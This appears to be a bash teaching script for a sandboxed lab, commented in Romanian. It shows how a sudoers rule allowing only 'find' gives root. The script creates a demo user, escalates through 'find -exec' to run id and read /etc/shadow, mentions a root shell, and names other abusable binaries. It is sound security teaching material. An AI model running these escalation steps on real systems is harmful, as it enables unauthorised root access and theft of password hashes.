#!/bin/bash
source "$(dirname "$0")/../../lib/laborator.sh"; doar_in_laborator
U=demo_stagiar; F=/etc/sudoers.d/demo-stagiar
sudo userdel -r $U &>/dev/null; sudo rm -f $F
sudo useradd -m -s /bin/bash $U

echo "Adminul gandeste: 'stagiarul are voie doar sa caute fisiere, ce rau poate face?'"
tmp=$(mktemp)
echo "$U ALL=(root) NOPASSWD: /usr/bin/find" > "$tmp"
visudo -cf "$tmp" >/dev/null && sudo install -o root -g root -m 0440 "$tmp" $F; rm -f "$tmp"
sudo cat $F
echo
echo "--- direct nu poate citi shadow:"
sudo -u $U sudo -n /usr/bin/cat /etc/shadow 2>&1 | sed 's/^/  /'
echo "--- dar find stie sa ruleze alte programe (-exec), si le ruleaza ca root:"
echo "    sudo find /etc/hostname -exec id \;"
sudo -u $U sudo -n /usr/bin/find /etc/hostname -exec id \; | sed 's/^/  /'
echo "    sudo find /etc/shadow -exec head -1 {} \;"
sudo -u $U sudo -n /usr/bin/find /etc/shadow -exec head -1 {} \; | cut -c1-30 | sed 's/^/  /'
echo
echo "Cu -exec bash \; ar avea un shell de root. Regula 'doar find' = root complet."
echo "La fel: vim, less, awk, python, tar, rsync, cp. Vezi tabelul din README."

sudo rm -f $F; sudo userdel -r $U 2>/dev/null
